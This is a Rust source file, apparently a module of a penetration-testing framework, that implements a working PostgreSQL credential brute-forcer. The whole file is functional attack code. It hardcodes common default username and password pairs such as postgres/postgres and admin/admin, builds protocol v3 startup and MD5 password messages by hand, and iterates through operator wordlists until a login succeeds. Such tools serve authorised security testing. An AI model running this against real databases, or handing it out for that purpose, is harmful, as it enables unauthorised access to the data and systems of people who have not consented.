//! PostgreSQL credential brute-force.
//!
//! Single-target probe — the scheduler handles CIDR / random / file / multi
//! fan-out. Each invocation tries default credentials first, then iterates
//! over operator-supplied wordlists via `crate::utils::creds_helper`.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PG_PORT: u16 = 5432;

/// Common defaults — covers Docker images, dev installs, IoT appliances.
const DEFAULT_PG_CREDS: &[(&str, &str)] = &[
    ("postgres", "postgres"),
    ("postgres", ""),
    ("postgres", "password"),
    ("postgres", "admin"),
    ("postgres", "root"),
    ("admin", "admin"),
    ("admin", "password"),
    ("root", "root"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "PostgreSQL Bruteforce".to_string(),
        description:
            "Tests PostgreSQL authentication via the protocol v3 startup flow. Cleartext (R 3) \
             and MD5 (R 5) auth methods supported; SASL/GSS/SSPI fall through as unsupported. \
             Tries common defaults first, then operator-supplied wordlists. Single-target — \
             scheduler does CIDR / random / file fan-out."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec!["https://www.postgresql.org/docs/current/protocol-flow.html".to_string()],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(5432),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "postgres",
            default_port: DEFAULT_PG_PORT,
            source_module: "creds/generic/postgres_bruteforce",
            defaults: DEFAULT_PG_CREDS,
            password_only: false,
            skip_precheck: false,
        },
        |host: String, port: u16, user: String, pass: String, timeout: std::time::Duration| async move {
            probe(&host, port, &user, &pass, timeout).await
        },
    )
    .await
}

/// One PostgreSQL auth attempt. Sends the v3 startup-message with the
/// supplied user, then either Password / Md5 response on demand.
/// Returns Success on `AuthenticationOk` (R 0), AuthFailed on
/// `ErrorResponse` (E), retryable Error on connection issues.
async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    use tokio::io::AsyncWriteExt;

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = match crate::utils::creds_helper::connect_with_timeout(&addr, timeout).await {
        Ok(s) => s,
        Err(e) => {
            return LoginResult::Error {
                message: format!("connect: {e}"),
                retryable: true,
            };
        }
    };

    let mut params = Vec::<u8>::new();
    params.extend_from_slice(b"user\0");
    params.extend_from_slice(user.as_bytes());
    params.push(0);
    params.extend_from_slice(b"database\0");
    // Connect to the conventional "postgres" maintenance DB, NOT a DB named after
    // the user. `database=user` made a valid superuser whose own DB doesn't exist
    // fail startup with ErrorResponse 3D000 (database does not exist), which we
    // read as a login failure — a false negative on otherwise-correct credentials.
    params.extend_from_slice(b"postgres");
    params.push(0);
    params.push(0); // trailing null

    let Ok(total_len) = u32::try_from(params.len().saturating_add(8)) else {
        return LoginResult::Error {
            message: "startup parameters too long".to_string(),
            retryable: false,
        };
    };
    let mut msg = Vec::with_capacity(8 + params.len());
    msg.extend_from_slice(&total_len.to_be_bytes());
    msg.extend_from_slice(&196608u32.to_be_bytes()); // protocol 3.0
    msg.extend_from_slice(&params);

    match tokio::time::timeout(timeout, stream.write_all(&msg)).await {
        Ok(Ok(())) => {}
        Ok(Err(e)) => {
            return LoginResult::Error {
                message: format!("write startup: {e}"),
                retryable: true,
            };
        }
        Err(e) => {
            return LoginResult::Error {
                message: format!("write startup timeout: {e}"),
                retryable: true,
            };
        }
    }

    let mut header = [0u8; 5];
    // Overall deadline for the whole auth exchange: each individual read has
    // its own timeout, but a server streaming ParameterStatus/notice
    // messages forever would otherwise keep a single attempt alive forever.
    // Bound both wall-clock (the attempt timeout) and message count.
    let deadline = std::time::Instant::now() + timeout;
    let mut messages_seen = 0usize;
    loop {
        messages_seen += 1;
        if messages_seen > 64 {
            return LoginResult::Error {
                message: "too many protocol messages during auth".to_string(),
                retryable: false,
            };
        }
        let remaining = match remaining_deadline(deadline) {
            Ok(r) => r,
            Err(res) => return res,
        };
        if let Err(e) =
            crate::utils::creds_helper::read_exact_with_timeout(&mut stream, &mut header, remaining)
                .await
        {
            return LoginResult::Error {
                message: format!("read header: {e}"),
                retryable: true,
            };
        }
        let [msg_type, m0, m1, m2, m3] = header;
        let msg_len = u32::from_be_bytes([m0, m1, m2, m3]);
        if !(5..=64 * 1024).contains(&msg_len) {
            return LoginResult::Error {
                message: format!("invalid message length {msg_len}"),
                retryable: false,
            };
        }
        let Ok(body_len) = usize::try_from(msg_len.saturating_sub(4)) else {
            return LoginResult::Error {
                message: format!("message length {msg_len} exceeds usize"),
                retryable: false,
            };
        };
        let mut body = vec![0u8; body_len];
        let remaining = match remaining_deadline(deadline) {
            Ok(r) => r,
            Err(res) => return res,
        };
        if body_len > 0
            && let Err(e) = crate::utils::creds_helper::read_exact_with_timeout(
                &mut stream,
                &mut body,
                remaining,
            )
            .await
        {
            return LoginResult::Error {
                message: format!("read body: {e}"),
                retryable: true,
            };
        }
        match msg_type {
            b'R' => {
                let auth_type = match body.get(..4).and_then(|s| <[u8; 4]>::try_from(s).ok()) {
                    Some(bytes) => u32::from_be_bytes(bytes),
                    None => {
                        return LoginResult::Error {
                            message: "short auth msg".to_string(),
                            retryable: false,
                        };
                    }
                };
                match auth_type {
                    0 => return LoginResult::Success,
                    3 => {
                        if let Err(res) =
                            write_pg_password(&mut stream, pass.as_bytes(), deadline, "pw").await
                        {
                            return res;
                        }
                    }
                    5 => {
                        let salt: &[u8] = match body.get(4..8) {
                            Some(s) => s,
                            None => {
                                return LoginResult::Error {
                                    message: "short md5 salt".to_string(),
                                    retryable: false,
                                };
                            }
                        };
                        let inner = format!(
                            "{:x}",
                            md5::compute(format!("{}{}", pass, user).as_bytes()) // audit-allow: PostgreSQL MD5 auth wire protocol
                        );
                        let mut hash_input = Vec::with_capacity(inner.len() + 4);
                        hash_input.extend_from_slice(inner.as_bytes());
                        hash_input.extend_from_slice(salt);
                        let outer = format!(
                            "md5{:x}",
                            md5::compute(&hash_input) // audit-allow: PostgreSQL MD5 auth wire protocol
                        );
                        if let Err(res) =
                            write_pg_password(&mut stream, outer.as_bytes(), deadline, "md5").await
                        {
                            return res;
                        }
                    }
                    other => {
                        return LoginResult::Error {
                            message: format!("unsupported auth method {other}"),
                            retryable: false,
                        };
                    }
                }
            }
            b'E' => {
                if let Some(code) = pg_error_sqlstate(&body)
                    && is_transient_sqlstate(code)
                {
                    return LoginResult::Error {
                        message: format!("postgres transient error {code}"),
                        retryable: true,
                    };
                }
                return LoginResult::AuthFailed;
            }
            _ => continue,
        }
    }
}

/// Return the non-zero time left until `deadline`, or a retryable deadline error.
fn remaining_deadline(deadline: std::time::Instant) -> std::result::Result<Duration, LoginResult> {
    match deadline.checked_duration_since(std::time::Instant::now()) {
        Some(r) if !r.is_zero() => Ok(r),
        _ => Err(LoginResult::Error {
            message: "overall postgres auth deadline exceeded".to_string(),
            retryable: true,
        }),
    }
}

/// Send a PostgreSQL v3 PasswordMessage (`'p'`) with overall deadline enforcement.
async fn write_pg_password(
    stream: &mut tokio::net::TcpStream,
    secret: &[u8],
    deadline: std::time::Instant,
    label: &str,
) -> std::result::Result<(), LoginResult> {
    use tokio::io::AsyncWriteExt;

    let Ok(plen) = u32::try_from(secret.len().saturating_add(5)) else {
        return Err(LoginResult::Error {
            message: format!("{label} payload too long"),
            retryable: false,
        });
    };
    let mut pw_msg = Vec::with_capacity(1 + 4 + secret.len() + 1);
    pw_msg.push(b'p');
    pw_msg.extend_from_slice(&plen.to_be_bytes());
    pw_msg.extend_from_slice(secret);
    pw_msg.push(0);
    let write_rem = remaining_deadline(deadline)?;
    match tokio::time::timeout(write_rem, stream.write_all(&pw_msg)).await {
        Ok(Ok(())) => Ok(()),
        Ok(Err(e)) => Err(LoginResult::Error {
            message: format!("write {label}: {e}"),
            retryable: true,
        }),
        Err(e) => Err(LoginResult::Error {
            message: format!("write {label} timeout: {e}"),
            retryable: true,
        }),
    }
}

/// Extract the 5-character SQLSTATE (`'C'` field) from a PostgreSQL v3 `ErrorResponse` body.
fn pg_error_sqlstate(body: &[u8]) -> Option<&str> {
    let mut pos = 0usize;
    while let Some(&field_type) = body.get(pos) {
        if field_type == 0 {
            break;
        }
        pos += 1;
        let rest = body.get(pos..)?;
        let nul_offset = rest.iter().position(|&b| b == 0)?;
        let val = rest.get(..nul_offset)?;
        if field_type == b'C' {
            return std::str::from_utf8(val).ok();
        }
        pos += nul_offset + 1;
    }
    None
}

/// Transient server-side SQLSTATEs (connection limits, startup in progress)
/// that must be retried rather than reported as wrong credentials.
fn is_transient_sqlstate(code: &str) -> bool {
    matches!(code, "53300" | "53400" | "57P03") || code.starts_with("08")
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/postgres_bruteforce",
    native
);
